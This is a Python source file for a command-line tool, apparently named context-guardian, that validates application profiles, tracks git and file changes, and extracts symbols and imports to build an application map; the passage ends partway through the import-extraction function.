#!/usr/bin/env python3
"""Build and query application context, validate profiles, and inspect changes."""

from __future__ import annotations

import argparse
import ast
import contextlib
import hashlib
import fnmatch
import functools
import glob
import json
import os
import posixpath
import re
import shlex
import subprocess
import sys
import tempfile
import time
import unicodedata
from datetime import datetime, timezone
from pathlib import Path, PurePosixPath
from typing import Any, Iterable, Iterator, NamedTuple


PROFILE_RELATIVE_PATH = Path(".app-context/profile.json")
RUNS_RELATIVE_PATH = Path(".app-context/runs")
SUPPORTED_SCHEMA_VERSION = 1
APP_ID_PATTERN = re.compile(r"^[a-z0-9]+(?:-[a-z0-9]+)*$")
REPORT_PATH_LIMIT = 100
FEATURE_MATCH_LIMIT = 50
# Of the features a change reaches without touching them, only the nearest few are
# worth reading in full; the others are listed by name.
NEAREST_FEATURE_LIMIT = 3
IMPACT_REPORT_LIMIT = 30
MAP_SCHEMA_VERSION = 1
MAP_RELATIVE_PATH = Path(".app-context/generated/application-map-v1.json")
MAP_QUERY_LIMIT = 100
MAX_IMPACT_DEPTH = 8
IMPACT_TRAVERSAL_LIMIT = 5_000
DEFAULT_IMPACT_EDGE_KINDS = ("calls", "contains", "feature-owns", "imports")
DEFAULT_MAX_RETRIES = 2
# The skill directory (SKILL.md, references/, scripts/), whether run from a clone
# or from the installed `context-guardian-cli` package.
PACKAGE_ROOT = Path(__file__).resolve().parent.parent
# Installed by `uv tool install context-guardian-cli`. Hooks and agent
# instructions call this command by name, so nothing machine-specific is written
# into an application repository.
CLI_COMMAND = "context-guardian"
# Run records are per-turn bookkeeping. Without a bound they accumulate one file
# per prompt for the life of the project.
RUN_RETENTION_SECONDS = 14 * 24 * 3600
RUN_RECORD_LIMIT = 500
RUN_ID_PATTERN = re.compile(r"^run-[a-zA-Z0-9_-]+$")
# An unfinished run older than this belongs to work nobody is doing any more.
OPEN_RUN_SECONDS = 12 * 3600
MAX_INDEXED_SOURCE_BYTES = 2_000_000
# Untracked files are fingerprinted at the start of every turn. A file past these
# limits is compared by size and modification time instead of by content.
BASELINE_HASH_FILE_BYTES = 5_000_000
BASELINE_HASH_TOTAL_BYTES = 100_000_000
EXCLUDED_DIRECTORY_NAMES = {
    ".git",
    ".hg",
    ".svn",
    ".idea",
    ".vscode",
    "Pods",
    "DerivedData",
    "node_modules",
}
# Usually generated or third-party, but also ordinary folder names (`src/coverage`).
# In a git repository `.gitignore` decides; without git the name has to.
OUTPUT_DIRECTORY_NAMES = {"build", "dist", "coverage", "vendor"}
LANGUAGE_BY_SUFFIX = {
    ".c": "c",
    ".cc": "cpp",
    ".cjs": "javascript",
    ".cpp": "cpp",
    ".cs": "csharp",
    ".css": "css",
    ".cts": "typescript",
    ".dart": "dart",
    ".go": "go",
    ".h": "c-header",
    ".hpp": "cpp-header",
    ".html": "html",
    ".java": "java",
    ".js": "javascript",
    ".jsx": "javascript-react",
    ".kt": "kotlin",
    ".kts": "kotlin",
    ".m": "objective-c",
    ".mjs": "javascript",
    ".mm": "objective-cpp",
    ".mts": "typescript",
    ".php": "php",
    ".py": "python",
    ".rb": "ruby",
    ".rs": "rust",
    ".scss": "scss",
    ".sh": "shell",
    ".sql": "sql",
    ".swift": "swift",
    ".ts": "typescript",
    ".tsx": "typescript-react",
    ".vue": "vue",
}
SYMBOL_PATTERNS: dict[str, list[tuple[str, re.Pattern[str]]]] = {
    "python": [
        ("class", re.compile(r"^\s*class\s+([A-Za-z_]\w*)")),
        ("function", re.compile(r"^\s*(?:async\s+)?def\s+([A-Za-z_]\w*)\s*\(")),
    ],
    "swift": [
        (
            "type",
            re.compile(
                r"^\s*(?:(?:public|private|internal|fileprivate|open|final)\s+)*"
                r"(?:class|struct|enum|protocol|actor|extension)\s+([A-Za-z_]\w*)"
            ),
        ),
        (
            "function",
            re.compile(
                r"^\s*(?:(?:public|private|internal|fileprivate|open|static|class|mutating)\s+)*"
                r"func\s+([A-Za-z_]\w*)\s*\("
            ),
        ),
    ],
    "kotlin": [
        (
            "type",
            re.compile(
                r"^\s*(?:(?:public|private|internal|protected|data|sealed|open|abstract)\s+)*"
                r"(?:class|interface|object|enum\s+class)\s+([A-Za-z_]\w*)"
            ),
        ),
        (
            "function",
            re.compile(
                r"^\s*(?:(?:public|private|internal|protected|suspend|inline|operator)\s+)*"
                r"fun\s+(?:<[^>]+>\s*)?([A-Za-z_]\w*)\s*\("
            ),
        ),
    ],
    "java": [
        (
            "type",
            re.compile(
                r"^\s*(?:(?:public|private|protected|static|final|abstract)\s+)*"
                r"(?:class|interface|enum|record)\s+([A-Za-z_]\w*)"
            ),
        ),
    ],
    "javascript": [],
    "javascript-react": [],
    "typescript": [],
    "typescript-react": [],
}
JS_SYMBOL_PATTERNS = [
    (
        "type",
        re.compile(
            r"^\s*(?:export\s+(?:default\s+)?)?(?:abstract\s+)?"
            r"(?:class|interface|type|enum)\s+([A-Za-z_$][\w$]*)"
        ),
    ),
    (
        "function",
        re.compile(
            r"^\s*(?:export\s+(?:default\s+)?)?(?:async\s+)?function\s+"
            r"([A-Za-z_$][\w$]*)\s*\("
        ),
    ),
    (
        "binding",
        re.compile(
            r"^\s*(?:export\s+)?(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*="
        ),
    ),
]
CALL_PATTERN = re.compile(r"\b([A-Za-z_$][\w$]*)\s*\(")
CALL_KEYWORDS = {
    "catch",
    "class",
    "def",
    "else",
    "for",
    "func",
    "function",
    "if",
    "new",
    "return",
    "sizeof",
    "super",
    "switch",
    "while",
}
JS_RESOLUTION_SUFFIXES = (
    ".ts",
    ".tsx",
    ".js",
    ".jsx",
    ".mjs",
    ".cjs",
    ".json",
)
# React Native picks one of these files for `./Foo`, depending on the platform.
PLATFORM_SUFFIXES = (".ios", ".android", ".native", ".web", ".macos", ".windows")
# An import may name the file the compiler will write: `./pay.js` for `pay.ts`.
COMPILED_SUFFIXES = {".js": (".ts", ".tsx"), ".jsx": (".tsx",), ".mjs": (".mts",), ".cjs": (".cts",)}
# `src/androidTest/kotlin/`, `src/testDebug/java/`, `src/commonTest/kotlin/`
JVM_TEST_SOURCE = re.compile(r"(^|/)src/(test[A-Z]\w*|\w+Test)/(java|kotlin)/")
IMPORT_STATEMENT_LINES = 200
# From this size on, one feature that covers nearly all code is worth a note.
WIDE_FEATURE_FILES = 30
TS_CONFIG_FILE = re.compile(r"^(ts|js)config(\.[\w-]+)?\.json$")
BABEL_CONFIG_FILE = re.compile(r"^(\.babelrc(\.json|\.[cm]?js)?|babel\.config\.(json|[cm]?js|ts))$")


class ProfileError(ValueError):
    """Raised when an application profile violates the shared contract."""


class MapError(ValueError):
    """Raised when an application map cannot be built, loaded, or queried."""


class LifecycleError(ValueError):
    """Raised when task baseline, run state, or lifecycle operation fails."""


class GitError(LifecycleError):
    """Git did not answer, so what changed is unknown. Never the same as "nothing changed"."""

    def __init__(self, message: str, returncode: int | None = None) -> None:
        super().__init__(message)
        self.returncode = returncode


class GitTimeout(GitError):
    """Git was started and is still silent: a lock, a sleeping disk, a stuck network folder."""


def require_string(value: Any, field: str) -> str:
    if not isinstance(value, str) or not value.strip():
        raise ProfileError(f"{field} must be a non-empty string")
    return value


def require_string_list(value: Any, field: str, *, allow_empty: bool = True) -> list[str]:
    if not isinstance(value, list) or (not allow_empty and not value):
        qualifier = "non-empty " if not allow_empty else ""
        raise ProfileError(f"{field} must be a {qualifier}array")
    for item in value:
        require_string(item, f"{field}[]")
    return value


def _leads_outside(path: str) -> bool:
    """Whether a path in a profile is, by its text alone, not inside the project."""
    normalized = _normalized_path(path.strip())
    return normalized in ("..", "~") or bool(re.match(r"(\.\./|/|~[^/]*/|\$|[A-Za-z]:)", normalized))


def referenced_files(profile: dict[str, Any]) -> set[str]:
    """Every rule and note the profile names."""
    named = set(profile.get("global_invariants", []))
    for feature in profile.get("features", []):
        named.update(feature.get("references", []), feature.get("invariants", []))
    return named


def split_by_location(project: Path, references: set[str]) -> tuple[list[str], list[str]]:
    """References that stay in the project, and those that leave it, by their text or through a symlink.

    An agent is told to read these files, so the repository must not be able to
    point it at a file of the person using it.
    """
    root = project.expanduser().resolve()
    inside: list[str] = []
    outside: list[str] = []
    for reference in sorted(references):
        try:
            if _leads_outside(reference):
                raise ValueError(reference)
            (root / reference).resolve().relative_to(root)
            inside.append(reference)
        except (ValueError, OSError, RuntimeError):
            outside.append(reference)
    return inside, outside


def validate_profile(profile: dict[str, Any]) -> None:
    if profile.get("schema_version") != SUPPORTED_SCHEMA_VERSION:
        raise ProfileError(
            f"schema_version must be {SUPPORTED_SCHEMA_VERSION}; "
            f"got {profile.get('schema_version')!r}"
        )
    app_id = require_string(profile.get("app_id"), "app_id")
    if not APP_ID_PATTERN.fullmatch(app_id):
        raise ProfileError("app_id must contain lowercase letters, digits, and hyphens only")
    require_string(profile.get("display_name"), "display_name")
    features = profile.get("features")
    if not isinstance(features, list):
        raise ProfileError("features must be an array")

    seen: set[str] = set()
    for index, feature in enumerate(features):
        prefix = f"features[{index}]"
        if not isinstance(feature, dict):
            raise ProfileError(f"{prefix} must be an object")
        feature_id = require_string(feature.get("id"), f"{prefix}.id")
        if feature_id in seen:
            raise ProfileError(f"duplicate feature id: {feature_id}")
        seen.add(feature_id)
        require_string_list(feature.get("triggers"), f"{prefix}.triggers", allow_empty=False)
        require_string_list(feature.get("references"), f"{prefix}.references", allow_empty=False)
        if "invariants" in feature:
            require_string_list(feature["invariants"], f"{prefix}.invariants")
        for optional in ("validation", "depends_on"):
            if optional in feature:
                require_string_list(feature[optional], f"{prefix}.{optional}")

    for index, feature in enumerate(features):
        for dep in feature.get("depends_on", []):
            if dep not in seen:
                raise ProfileError(f"features[{index}].depends_on contains unknown feature id: {dep}")
            if dep == feature.get("id"):
                raise ProfileError(f"features[{index}].depends_on cannot depend on itself: {dep}")

    if "global_invariants" in profile:
        require_string_list(profile["global_invariants"], "global_invariants")
    if "intentional_differences" in profile:
        require_string_list(profile["intentional_differences"], "intentional_differences")
    if "stacks" in profile:
        require_string_list(profile["stacks"], "stacks")
    if "hooks" in profile:
        hooks = profile["hooks"]
        if not isinstance(hooks, dict):
            raise ProfileError("hooks must be an object")
        for flag in ("preflight",):
            if flag in hooks and not isinstance(hooks[flag], bool):
                raise ProfileError(f"hooks.{flag} must be a boolean")
    if "twin_project" in profile:
        # Only a folder next to this one: a profile must not point the engine at any other place.
        if not re.fullmatch(r"\.\./(?!\.{1,2}$)[^/\\]+", require_string(profile["twin_project"], "twin_project")):
            raise ProfileError('twin_project must name a folder next to this one, for example "../android"')
    if "map" in profile:
        map_options = profile["map"]
        if not isinstance(map_options, dict):
            raise ProfileError("map must be an object")
        if "auto_refresh" in map_options and not isinstance(map_options["auto_refresh"], bool):
            raise ProfileError("map.auto_refresh must be a boolean")
    if "commands" in profile:
        commands = profile["commands"]
        if not isinstance(commands, dict):
            raise ProfileError("commands must be an object")
        for cmd_type in ("quick", "full", "trusted"):
            if cmd_type in commands:
                require_string_list(commands[cmd_type], f"commands.{cmd_type}")


def _read_problem(exc: Exception) -> str:
    """Why a file could not be read, in words that say what to repair."""
    if isinstance(exc, UnicodeDecodeError):
        return "it is not saved as UTF-8 text"
    if isinstance(exc, json.JSONDecodeError):
        return f"it is not plain JSON (comments and trailing commas are not allowed): {exc}"
    return str(exc)


def load_profile(project: Path) -> dict[str, Any]:
    profile_path = project / PROFILE_RELATIVE_PATH
    if not profile_path.is_file():
        raise ProfileError(
            f"profile not found: {profile_path}. To set this application up, run: "
            f"{engine_command('bootstrap', project)}"
        )
    try:
        value = json.loads(profile_path.read_text(encoding="utf-8"))
    except (OSError, ValueError) as exc:
        raise ProfileError(f"cannot read profile {profile_path}: {_read_problem(exc)}") from exc
    if not isinstance(value, dict):
        raise ProfileError("profile root must be a JSON object")
    validate_profile(value)
    return value


# One call may take GIT_TIMEOUT_SECONDS; a project that stayed silent is not asked again
# for GIT_PAUSE_SECONDS. A hook of a folder with several applications adds these up, and the
# runtime ends it after CLAUDE_HOOK_TIMEOUT_SECONDS without telling anyone. So all git calls
# of one hook together get GIT_HOOK_SECONDS, which leaves time to report.
GIT_TIMEOUT_SECONDS = 15.0
GIT_PAUSE_SECONDS = 30.0
GIT_HOOK_SECONDS = 40.0
GIT_SILENT = "git did not answer"
GIT_TIME_USED_UP = "git took too long to answer"
_git_silent_since: dict[str, float] = {}
_git_seconds_left: float | None = None  # None: no common limit


@contextlib.contextmanager
def git_time_limit(seconds: float) -> Iterator[None]:
    """Give all git calls made inside this many seconds together."""
    global _git_seconds_left
    outer, _git_seconds_left = _git_seconds_left, seconds
    try:
        yield
    finally:
        _git_seconds_left = outer


def git_was_silent(reason: str) -> bool:
    """Whether a recorded cause was a silent git, which may answer next time.

    A missing git or repository stays missing until a person does something. The cause is
    kept as text in run records, so it is recognised by its text.
    """
    return GIT_SILENT in reason or GIT_TIME_USED_UP in reason


def _run_git(project: Path, args: list[str], **options: Any) -> subprocess.CompletedProcess[Any]:
    global _git_seconds_left
    timed_out = f"{GIT_SILENT} within {GIT_TIMEOUT_SECONDS:g} seconds"
    silent_since = _git_silent_since.get(str(project))
    if silent_since is not None and time.monotonic() - silent_since < GIT_PAUSE_SECONDS:
        raise GitTimeout(timed_out)
    seconds = GIT_TIMEOUT_SECONDS
    if _git_seconds_left is not None and _git_seconds_left < seconds:
        seconds = _git_seconds_left
        timed_out = f"{GIT_TIME_USED_UP}, so the time of this hook was used up"
        if seconds <= 0:
            _git_silent_since[str(project)] = time.monotonic()
            raise GitTimeout(timed_out)
    started = time.monotonic()
    try:
        process = subprocess.run(
            ["git", "-C", str(project), "-c", "core.quotePath=false", *args],
            check=False, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=seconds, **options,
        )
    except subprocess.TimeoutExpired as exc:
        _git_silent_since[str(project)] = time.monotonic()
        raise GitTimeout(timed_out) from exc
    except FileNotFoundError as exc:
        raise GitError("git was not found. Install it, or add its folder to PATH, then run this again") from exc
    except OSError as exc:
        raise GitError(f"git could not be started: {exc}") from exc
    finally:
        if _git_seconds_left is not None:
            _git_seconds_left -= time.monotonic() - started
    _git_silent_since.pop(str(project), None)
    return process


def _git_lines(project: Path, args: list[str]) -> list[str]:
    """Output lines of a git command; a failure is raised, never an empty answer."""
    process = _run_git(project, args, encoding="utf-8", errors="replace")
    if process.returncode != 0:
        said = process.stderr.strip().splitlines()
        raise GitError(said[0][:300] if said else f"git {args[0]} failed", process.returncode)
    if "-z" in args:  # file names as they are, without quotes or escapes
        return [name for name in process.stdout.split("\0") if name]
    return [line.strip() for line in process.stdout.splitlines() if line.strip()]


def git_output(project: Path, args: list[str]) -> list[str]:
    """For details that may be missing. What decides a result uses `_git_lines`."""
    try:
        return _git_lines(project, args)
    except GitError:
        return []


def _head_commit(project: Path) -> str | None:
    """The current commit; None in a repository that has none yet."""
    try:
        return _git_lines(project, ["rev-parse", "--verify", "--quiet", "HEAD"])[0]
    except GitError as error:
        if error.returncode == 1:
            return None
        raise


def _git_dirty_paths(project: Path, head: str | None) -> list[str]:
    """Tracked files that differ from the last commit; before the first one, all that are staged."""
    return _git_changed_paths(project, "HEAD") if head else _git_lines(project, ["ls-files", "--cached", "-z"])


def _git_changed_paths(project: Path, *revisions: str) -> list[str]:
    """Paths that differ, relative to `project`.

    Git prints paths from the repository root unless told otherwise, which never
    match a profile when the application lives in a subdirectory. Rename
    detection is off because it reports only the new name of a moved file.
    """
    return _git_lines(project, ["diff", "--name-only", "--no-renames", "--relative", "-z", *revisions])


def _committed_files(project: Path, commit: str | None) -> dict[str, str]:
    """Path -> git object id of every file in a commit, none without one. Raises GitError."""
    if commit is None:
        return {}
    if commit.startswith("-") or not re.match(r"^[\w./@^~{}:+-]+$", commit):
        raise GitError(f"not a commit: {commit!r}")
    entries = _git_lines(project, ["ls-tree", "-r", "-z", commit])
    return {path: details.split()[2] for details, _tab, path in (e.partition("\t") for e in entries)}


PROTECTED_PARTS_VARIABLE = "CONTEXT_GUARD_PROTECTED_COMPONENT_SUBSTRINGS"


@functools.lru_cache(maxsize=8)
def _protected_tokens(value: str) -> tuple[str, ...]:
    try:
        tokens = json.loads(value)
    except ValueError:
        tokens = None
    if not isinstance(tokens, list) or any(not isinstance(x, str) or not x for x in tokens):
        raise MapError(
            f"the environment variable {PROTECTED_PARTS_VARIABLE} must be a JSON list of "
            'non-empty strings, for example ["private"]; correct or unset it'
        )
    return tuple(token.casefold() for token in tokens)


def protected_name_parts() -> tuple[str, ...]:
    """Texts that keep a file or folder out of every scan (see profile-schema.md)."""
    return _protected_tokens(os.environ.get(PROTECTED_PARTS_VARIABLE, "[]"))


def _protected_path(path: str | Path) -> bool:
    """One lexical discovery rule for every file the engine looks at."""
    parts = Path(str(path).replace("\\", "/")).parts
    tokens = protected_name_parts()
    return any(part.casefold() == ".app-context" or
               any(token in part.casefold() for token in tokens) for part in parts)


def _safe_repository_path(project: Path, relative: str) -> bool:
    path = Path(relative.replace("\\", "/"))
    if path.is_absolute() or ".." in path.parts or _protected_path(path):
        return False
    if any(part in EXCLUDED_DIRECTORY_NAMES for part in path.parts):
        return False
    candidate = project / path
    # Do not resolve or inspect link targets; discard every symlink component.
    for parent in (candidate, *candidate.parents):
        if parent == project:
            break
        if parent.is_symlink():
            return False
    return True


def _is_task_relevant_path(path: str) -> bool:
    if _protected_path(path):
        return False
    normalized = path.replace("\\", "/")
    # Machine-written bookkeeping is not a task change. Leaving findings.json in
    # made the watcher notice its own output: each scan rewrote the file, the
    # rewritten file became a changed path, the changed path changed the
    # finding's fingerprint, and a quiet project produced a new finding every
    # twenty seconds forever. Hand-written context (profile.json, invariants,
    # features) is not application code either; `changed_context_files` watches it.
    if normalized in (".app-context/findings.json", ".app-context/watcher.json"):
        return False
    if normalized.startswith(".app-context/runs/") or normalized.startswith(".app-context/generated/"):
        return False
    parts = Path(normalized).parts
    if any(part in EXCLUDED_DIRECTORY_NAMES for part in parts):
        return False
    return True


def _sha256_file(path: Path) -> str | None:
    if ".." in path.parts or _protected_path(path) or any(p.is_symlink() for p in (path, *path.parents)):
        return None
    return _hash_file(path)


def _is_binary(beginning: bytes) -> bool:
    return b"\0" in beginning[:8000]  # the way git decides it


def _content_hash(chunks: Iterable[bytes]) -> str:
    """Identifies content, not line endings: git may write the same text with either.

    With `core.autocrlf`, common on Windows, a checkout turns LF into CRLF.
    """
    hasher = hashlib.sha256()
    binary: bool | None = None
    held = b""  # a CR at the end of a chunk, whose LF may come with the next one
    for chunk in chunks:
        if binary is None:
            binary = _is_binary(chunk)
        if not binary:
            chunk = held + chunk
            held = b"\r" if chunk.endswith(b"\r") else b""
            chunk = chunk[:len(chunk) - len(held)].replace(b"\r\n", b"\n")
        hasher.update(chunk)
    hasher.update(held)
    return hasher.hexdigest()


def _hash_file(path: Path) -> str | None:
    if not path.is_file():
        return None
    try:
        with path.open("rb") as f:
            return _content_hash(iter(lambda: f.read(65536), b""))
    except OSError:
        return None


def changed_files(project: Path, base: str | None) -> list[str]:
    paths: set[str] = set()
    head = _head_commit(project)
    if base:
        # A base starting with "-" would be read by git as an option
        # (`--output=<file>` writes a file).
        if base.startswith("-") or not re.match(r"^[\w./@^~{}:+-]+$", base):
            raise MapError(f"invalid --base revision: {base!r}")
        paths.update(_git_changed_paths(project, f"{base}...HEAD"))
    paths.update(_git_dirty_paths(project, head))
    paths.update(_git_lines(project, ["ls-files", "--others", "--exclude-standard", "-z"]))
    return sorted(path for path in paths if _is_task_relevant_path(path))


def _untracked_identity(project: Path, relative: str, recorded: str | None = None, *, by_stat: bool = False) -> str | None:
    """What identifies the content of an untracked file; None when it is gone.

    A recorded `stat:` identity is always compared with another `stat:` identity,
    so a file that crosses the size limit between two calls still compares.
    """
    path = project / relative
    try:
        if path.is_symlink():
            return f"link:{os.readlink(path)}"
        if not path.is_file():
            return None
        if by_stat or (recorded or "").startswith("stat:"):
            stat = path.stat()
            return f"stat:{stat.st_size}:{stat.st_mtime_ns}"
    except OSError:
        return None
    return _hash_file(path)


def _untracked_identities(project: Path, paths: list[str]) -> dict[str, str | None]:
    identities: dict[str, str | None] = {}
    budget = BASELINE_HASH_TOTAL_BYTES
    for relative in paths:
        try:
            size = (project / relative).lstat().st_size
        except OSError:
            size = 0
        by_stat = size > BASELINE_HASH_FILE_BYTES or size > budget
        if not by_stat:
            budget -= size
        identities[relative] = _untracked_identity(project, relative, by_stat=by_stat)
    return identities


def _is_curated_context_path(path: str, profile: dict[str, Any] | None) -> bool:
    """The profile, a rule, or a feature note: hand-written, never generated."""
    parts = PurePosixPath(path.replace("\\", "/")).parts
    if not parts or parts[-1].startswith("."):
        return False
    if parts == (".app-context", "profile.json"):
        return True
    if len(parts) > 2 and parts[0] == ".app-context" and parts[1] in ("invariants", "features"):
        return True
    return path in _profile_context_paths(profile)


def _context_change(path: str, exists: bool, profile: dict[str, Any] | None) -> dict[str, str]:
    """A curated file that differs: which file, what happened, and what it is."""
    listed = list((profile or {}).get("global_invariants", []))
    for feature in (profile or {}).get("features", []):
        listed.extend(feature.get("invariants", []))
    rules = {_normalized_path(item) for item in listed}
    kind = "profile" if path == PROFILE_RELATIVE_PATH.as_posix() else (
        "rule" if path in rules or path.startswith(".app-context/invariants/") else "note"
    )
    return {"path": path, "change": "changed" if exists else "deleted", "kind": kind}


def _loaded_profile(project: Path) -> dict[str, Any] | None:
    try:
        return load_profile(project)
    except ProfileError:
        return None


def _normalized_path(path: str) -> str:
    """`./docs/rules.md` and `docs\\rules.md` -> `docs/rules.md`, the way git writes it."""
    return posixpath.normpath(path.replace("\\", "/"))


def _profile_context_paths(profile: dict[str, Any] | None) -> set[str]:
    """Rules wherever the profile keeps them, and notes below `.app-context/`."""
    if not profile:
        return set()
    features = profile.get("features", [])
    rules = set(profile.get("global_invariants", []))
    notes: set[str] = set()
    for feature in features:
        rules.update(feature.get("invariants", []))
        notes.update(feature.get("references", []))
    selected = rules | {note for note in notes if _normalized_path(note).startswith(".app-context/")}
    generated = (".app-context/runs/", ".app-context/generated/")
    return {
        path for path in map(_normalized_path, selected)
        if not _leads_outside(path) and not path.startswith(generated)
    }


def _curated_context_snapshot(project: Path) -> dict[str, str]:
    """Content of the hand-written context, whether or not git tracks it."""
    profile = _loaded_profile(project)
    paths = {PROFILE_RELATIVE_PATH.as_posix(), *_profile_context_paths(profile)}
    for folder in ("invariants", "features"):
        for root, directories, names in os.walk(project / ".app-context" / folder):
            directories.sort()
            paths.update((Path(root) / name).relative_to(project).as_posix() for name in names)
    snapshot: dict[str, str] = {}
    for path in sorted(paths):
        if not _is_curated_context_path(path, profile) or (project / path).is_symlink():
            continue
        digest = _hash_file(project / path)
        if digest:
            snapshot[path] = digest
    return snapshot


def changed_context_files(project: Path, baseline: dict[str, Any]) -> list[dict[str, str]]:
    """Curated files changed or deleted since the baseline. New files are not reported."""
    recorded = baseline.get("context_files")
    if not isinstance(recorded, dict):
        return []  # a run record from an older version
    profile = _loaded_profile(project)
    current = {path: _hash_file(project / path) for path in sorted(recorded)}
    return [
        _context_change(path, digest is not None, profile)
        for path, digest in current.items() if digest != recorded[path]
    ]


def uncommitted_context_files(project: Path, base: str | None = None) -> list[dict[str, str]]:
    """The same question answered from git, for commands without a baseline."""
    profile = _loaded_profile(project)
    paths = set(_git_dirty_paths(project, _head_commit(project)))
    if base:
        paths.update(_git_changed_paths(project, f"{base}...HEAD"))
    return [
        _context_change(path, (project / path).is_file(), profile)
        for path in sorted(paths) if _is_curated_context_path(path, profile)
    ]


def _git_file_inventory(project: Path) -> list[str] | None:
    try:
        process = _run_git(project, ["ls-files", "--cached", "--others", "--exclude-standard", "-z"])
    except GitTimeout as exc:
        # A repository; without git its ignored files would be taken for its own.
        raise MapError(str(exc)) from exc
    except GitError:
        return None  # git is not installed
    if process.returncode != 0:
        return None
    return sorted(
        value.decode("utf-8", errors="surrogateescape")
        for value in process.stdout.split(b"\0")
        if value
    )


def _filesystem_inventory(project: Path) -> list[str]:
    paths: list[str] = []
    for root, directory_names, file_names in os.walk(project):
        directory_names[:] = sorted(
            name for name in directory_names if name not in EXCLUDED_DIRECTORY_NAMES | OUTPUT_DIRECTORY_NAMES
            and not _protected_path(name) and not (Path(root) / name).is_symlink()
        )
        root_path = Path(root)
        for name in sorted(file_names):
            if _protected_path(name):
                continue
            path = root_path / name
            if path.is_symlink():
                continue
            try:
                relative = path.relative_to(project).as_posix()
            except ValueError:
                continue
            paths.append(relative)
    return sorted(paths)


def repository_files(project: Path) -> tuple[list[str], str]:
    if not project.is_dir():
        raise MapError(f"project directory not found: {project}")
    git_paths = _git_file_inventory(project)
    paths = git_paths if git_paths is not None else _filesystem_inventory(project)
    filtered = [
        path
        for path in paths
        if _safe_repository_path(project, path) and (project / path).is_file()
    ]
    return sorted(set(filtered)), "git" if git_paths is not None else "filesystem"


def infer_role(path: str) -> str:
    lowered_parts = [part.lower() for part in Path(path).parts]
    name = Path(path).name.lower()
    if any(part in {"test", "tests", "__tests__", "spec", "specs"} for part in lowered_parts):
        return "test"
    if JVM_TEST_SOURCE.search(path.replace("\\", "/")):
        return "test"
    if name.startswith("test_") or any(token in name for token in (".test.", ".spec.", "_test.")):
        return "test"
    if len(lowered_parts) > 1 and lowered_parts[0] in OUTPUT_DIRECTORY_NAMES:
        return "generated"  # a committed `dist/` or `vendor/` at the root: listed, not read
    if any(part in {"scripts", "tools", "bin"} for part in lowered_parts):
        return "tooling"
    if any(part in {"assets", "images", "fonts", "public", "resources"} for part in lowered_parts):
        return "asset"
    if Path(path).suffix.lower() in LANGUAGE_BY_SUFFIX:
        return "source"
    if name in {
        "package.json",
        "app.json",
        "podfile",
        "gemfile",
        "cargo.toml",
        "go.mod",
        "build.gradle",
        "settings.gradle",
    } or Path(path).suffix.lower() in {".json", ".toml", ".yaml", ".yml", ".xml"}:
        return "configuration"
    return "other"


def extract_symbols_python_ast(text: str, path: str) -> list[dict[str, Any]]:
    tree = ast.parse(text, filename=path)
    symbols: list[dict[str, Any]] = []

    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            kind = (
                "class"
                if isinstance(node, ast.ClassDef)
                else ("async_function" if isinstance(node, ast.AsyncFunctionDef) else "function")
            )
            name = node.name
            line = getattr(node, "lineno", 1)
            col = getattr(node, "col_offset", 0)
            end_line = getattr(node, "end_lineno", line)

            bases: list[str] = []
            if isinstance(node, ast.ClassDef):
                for b in node.bases:
                    if isinstance(b, ast.Name):
                        bases.append(b.id)
                    elif isinstance(b, ast.Attribute):
                        bases.append(b.attr)

            decorators: list[str] = []
            for d in node.decorator_list:
                if isinstance(d, ast.Name):
                    decorators.append(d.id)
                elif isinstance(d, ast.Attribute):
                    decorators.append(d.attr)
                elif isinstance(d, ast.Call):
                    if isinstance(d.func, ast.Name):
                        decorators.append(d.func.id)
                    elif isinstance(d.func, ast.Attribute):
                        decorators.append(d.func.attr)

            sym: dict[str, Any] = {
                "id": f"symbol:{path}:{kind}:{name}:{line}",
                "kind": "symbol",
                "symbol_kind": kind,
                "name": name,
                "path": path,
                "line": line,
                "column": col,
                "end_line": end_line,
                "language": "python",
                "confidence": "exact",
                "analyzer": "python-ast@1",
            }
            if bases:
                sym["bases"] = bases
            if decorators:
                sym["decorators"] = decorators
            symbols.append(sym)

    return sorted(symbols, key=lambda s: (s["line"], s["name"]))


def extract_imports_python_ast(text: str, path: str) -> list[dict[str, Any]]:
    tree = ast.parse(text, filename=path)
    edges: list[dict[str, Any]] = []

    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                specifier = alias.name
                line = getattr(node, "lineno", 1)
                bindings = [{"imported": alias.name, "local": alias.asname or alias.name}]
                edges.append(
                    {
                        "kind": "imports",
                        "from": f"file:{path}",
                        "to": f"module:{specifier}",
                        "specifier": specifier,
                        "path": path,
                        "line": line,
                        "language": "python",
                        "bindings": bindings,
                        "resolved": False,
                        "confidence": "exact",
                        "analyzer": "python-ast@1",
                    }
                )
        elif isinstance(node, ast.ImportFrom):
            level = getattr(node, "level", 0)
            module = getattr(node, "module", "") or ""
            specifier = ("." * level) + module
            line = getattr(node, "lineno", 1)
            bindings = []
            for alias in node.names:
                if alias.name != "*":
                    bindings.append({"imported": alias.name, "local": alias.asname or alias.name})
            edges.append(
                {
                    "kind": "imports",
                    "from": f"file:{path}",
                    "to": f"module:{specifier}",
                    "specifier": specifier,
                    "path": path,
                    "line": line,
                    "language": "python",
                    "bindings": bindings,
                    "resolved": False,
                    "confidence": "exact",
                    "analyzer": "python-ast@1",
                }
            )

    return sorted(edges, key=lambda e: (e["line"], e["specifier"]))


def extract_symbols(text: str, language: str, path: str) -> list[dict[str, Any]]:
    if language == "python":
        try:
            return extract_symbols_python_ast(text, path)
        except Exception:
            pass

    patterns = (
        JS_SYMBOL_PATTERNS
        if language
        in {
            "javascript",
            "javascript-react",
            "typescript",
            "typescript-react",
        }
        else SYMBOL_PATTERNS.get(language, [])
    )
    symbols: list[dict[str, Any]] = []
    seen: set[tuple[str, str, int]] = set()
    for line_number, line in enumerate(text.splitlines(), start=1):
        for kind, pattern in patterns:
            match = pattern.search(line)
            if not match:
                continue
            name = match.group(1)
            identity = (kind, name, line_number)
            if identity in seen:
                continue
            seen.add(identity)
            symbols.append(
                {
                    "id": f"symbol:{path}:{kind}:{name}:{line_number}",
                    "kind": "symbol",
                    "symbol_kind": kind,
                    "name": name,
                    "path": path,
                    "line": line_number,
                    "column": len(line) - len(line.lstrip()),
                    "language": language,
                    "confidence": "inferred",
                    "analyzer": "regex-symbols@1",
                }
            )
            break
    return symbols


def extract_imports(text: str, language: str, path: str) -> list[dict[str, Any]]:
    if language == "python":
        try:
            return extract_imports_python_ast(text, path)
        except Exception:
            pass

